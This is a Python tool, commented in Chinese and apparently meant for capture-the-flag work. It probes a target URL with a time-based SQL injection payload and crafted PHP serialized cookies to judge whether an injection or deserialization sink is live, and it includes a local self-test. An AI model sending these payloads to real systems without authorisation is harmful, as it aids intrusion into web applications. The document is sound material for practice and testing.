#!/usr/bin/env python3
"""sinkpreflight —— sink 前置可行性判定:先分清"没漏洞"还是"依赖没起来"。

定位:两类最贵的空转都源于同一个错误——**把"依赖缺失/sink 不可达"当成"再试一次"**:
  ① 时间盲注:所有 payload 都在 0.03s 返回,于是反复换函数/换大小写/上 sqlmap;
     真实原因常是**数据库没随容器部署**(或连接挂死),任何 SQL 都不会执行;
  ② 反序列化:任意 cookie 都放行且响应一致,于是开始爆类名;
     真实原因常是**这个部署根本没走 unserialize()**。
本工具用统计判据把这两种情况提前判死,把时间还给别的题。

子命令:
  timing  基线 vs 延时 payload 各重复 N 次,比较中位数;
          差异 < 0.5×预期 → 判定 NO_DB / NOT_INJECTABLE(不是"再试一次")
  deser   正常串 vs 畸形串 的响应签名;完全一致 → 判定 SINK_UNREACHED

用法:
  sinkpreflight.py timing --url 'http://h/send.php' --data-tpl 'fullname={V}&x=1' \\
      --payload "zq' OR SLEEP(3)-- -" --sleep 3 --repeats 3
  sinkpreflight.py deser --url 'http://h/index.php' --cookie-name data \\
      --benign 'a:1:{i:0;i:1;}' --malformed 'O:4:"ZZ":0:{}'

退出码:0=有信号(值得继续);1=判死(建议换题/换建模);2=连通失败。
"""
import argparse
import base64
import hashlib
import statistics
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (sinkpreflight)"


def send(cfg, value, extra_cookie=None):
    h = {"User-Agent": UA}
    if cfg.cookie:
        h["Cookie"] = cfg.cookie
    if extra_cookie:
        h["Cookie"] = extra_cookie
    tpl = cfg.data_tpl.replace("{V}", urllib.parse.quote(value))
    data = tpl.encode() if cfg.data_tpl else None
    if data is not None:
        h["Content-Type"] = "application/x-www-form-urlencoded"
    t0 = time.time()
    try:
        r = urllib.request.urlopen(urllib.request.Request(cfg.url, data=data, headers=h),
                                   timeout=cfg.timeout)
        st, body = r.status, r.read()
    except urllib.error.HTTPError as e:
        st, body = e.code, e.read()
    except Exception:  # noqa: BLE001
        st, body = -1, b""
    return time.time() - t0, st, body


def sig(st, b):
    return (st, len(b), hashlib.sha1(b[:4096]).hexdigest()[:10])


def cmd_timing(cfg):
    print(f"== 基线 {cfg.repeats} 次 / payload {cfg.repeats} 次")
    base, pl = [], []
    for _ in range(cfg.repeats):
        base.append(send(cfg, cfg.benign)[0])
        pl.append(send(cfg, cfg.payload)[0])
    mb, mp = statistics.median(base), statistics.median(pl)
    print(f"   基线中位数 {mb:.3f}s  payload 中位数 {mp:.3f}s  差 {mp - mb:+.3f}s")
    if mp - mb >= 0.5 * cfg.sleep:
        print(f"[+] 存在时间差(≥{0.5 * cfg.sleep:.1f}s):SQL 在执行,值得继续做盲注。")
        return 0
    if mp - mb >= 0.2:
        print("[!] 有轻微延迟但不足预期:可能是网络抖动/限速;加大 --repeats 再判一次。")
        return 0
    print("[-] 判死:payload 与基线耗时无差异。")
    print("    结论:该点**不执行 SQL**(数据库未部署/连接挂死/参数未进查询),")
    print("          或这不是注入点。换题或换建模,不要继续换函数重试。")
    return 1


def cmd_deser(cfg):
    ck_base = f"{cfg.cookie_name}={urllib.parse.quote(base64.b64encode(cfg.benign.encode()).decode())}"
    ck_bad = f"{cfg.cookie_name}={urllib.parse.quote(base64.b64encode(cfg.malformed.encode()).decode())}"
    t1, st1, b1 = send(cfg, "", extra_cookie=ck_base)
    t2, st2, b2 = send(cfg, "", extra_cookie=ck_bad)
    s1, s2 = sig(st1, b1), sig(st2, b2)
    print(f"   正常串 {s1}  {t1:.3f}s")
    print(f"   畸形串 {s2}  {t2:.3f}s")
    if s1 != s2:
        print("[+] 响应不同:该 cookie **确实被反序列化**。继续找 gadget/触发点。")
        return 0
    # 再来一发明显非法的(非 base64 / 空)
    t3, st3, b3 = send(cfg, "", extra_cookie=f"{cfg.cookie_name}=!!!notbase64!!!")
    s3 = sig(st3, b3)
    print(f"   非 base64 {s3}  {t3:.3f}s")
    if s3 != s1:
        print("[+] 非法输入才有差异:入口会处理该 cookie,但对象链可能没到 verifier;")
        print("    继续试:换对象名/__wakeup/__destruct 触发点。")
        return 0
    print("[-] 三种输入响应完全一致:该部署**没有到达反序列化 sink**。")
    print("    结论:不要继续爆类名。换题,或先找真正处理 cookie 的入口(路径/方法/参数)。")
    return 1


def selftest():
    import threading
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    mode = {"v": "live"}

    class Live(BaseHTTPRequestHandler):
        def _p(self, body, code=200):
            b = body.encode()
            self.send_response(code)
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)

        def do_POST(self):
            n = int(self.headers.get("Content-Length") or 0)
            body = urllib.parse.parse_qs(self.rfile.read(n).decode()).get("v", [""])[0]
            if "SLEEP" in body:
                time.sleep(0.4)
            self._p("ok")

        def do_GET(self):
            ck = self.headers.get("Cookie") or ""
            if mode["v"] == "live" and "data=" in ck:
                val = urllib.parse.unquote(ck.split("data=")[1])
                try:
                    raw = base64.b64decode(val).decode()
                except Exception:  # noqa: BLE001
                    self._p("bad cookie format", 500)
                    return
                if "ZZ" in raw:
                    self._p("unserialize(): Class ZZ not found", 500)
                    return
            self._p("ok")

        def log_message(self, *a):
            pass

    srv = ThreadingHTTPServer(("127.0.0.1", 0), Live)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{port}"

    ok = []
    cfg = argparse.Namespace(url=base + "/send.php", data_tpl="v={V}", payload="zq' OR SLEEP(3)-- -",
                             benign="zq", sleep=3, repeats=2, timeout=5, cookie="",
                             cookie_name="data", benign_ser="a:1:{i:0;i:1;}",
                             malformed='O:4:"ZZ":0:{}')
    print("== timing(有 DB)")
    rc1 = cmd_timing(cfg)
    print("\n== deser(可达)")
    cfgbenign = cfg.benign_ser
    cfg2 = argparse.Namespace(**vars(cfg))
    cfg2.benign = cfgbenign
    cfg2.data_tpl = ""   # deser 走 GET + Cookie(不要带 POST body,否则打到别的分支)
    rc2 = cmd_deser(cfg2)
    print("\n== deser(不可达:响应恒等)")
    mode["v"] = "dead"
    rc3 = cmd_deser(cfg2)
    srv.shutdown()
    ok.append(("timing 有信号", rc1 == 0))
    ok.append(("deser 有信号", rc2 == 0))
    ok.append(("deser 无信号时判死", rc3 == 1))
    print()
    for name, v in ok:
        print(f"[{'PASS' if v else 'FAIL'}] {name}")
    fails = sum(1 for _, v in ok if not v)
    print(f"selftest {'OK' if fails == 0 else 'FAILED'} ({len(ok) - fails}/{len(ok)})")
    return 0 if fails == 0 else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="sink 前置可行性判定")
    sub = ap.add_subparsers(dest="cmd")

    def common(sp):
        sp.add_argument("--url", required=True)
        sp.add_argument("--data-tpl", default="", help="POST 模板,含 {V}")
        sp.add_argument("--cookie", default="")
        sp.add_argument("--timeout", type=float, default=10)
        sp.add_argument("--repeats", type=int, default=3)

    p1 = sub.add_parser("timing")
    common(p1)
    p1.add_argument("--benign", default="zq")
    p1.add_argument("--payload", required=True)
    p1.add_argument("--sleep", type=float, default=3.0)
    p2 = sub.add_parser("deser")
    common(p2)
    p2.add_argument("--cookie-name", default="data")
    p2.add_argument("--benign", dest="benign_ser", default="a:1:{i:0;i:1;}")
    p2.add_argument("--malformed", default='O:4:"ZZ":0:{}')
    a = ap.parse_args()
    if a.cmd == "timing":
        return cmd_timing(a)
    if a.cmd == "deser":
        a.benign = a.benign_ser
        return cmd_deser(a)
    ap.print_help()
    return 2


if __name__ == "__main__":
    sys.exit(main())
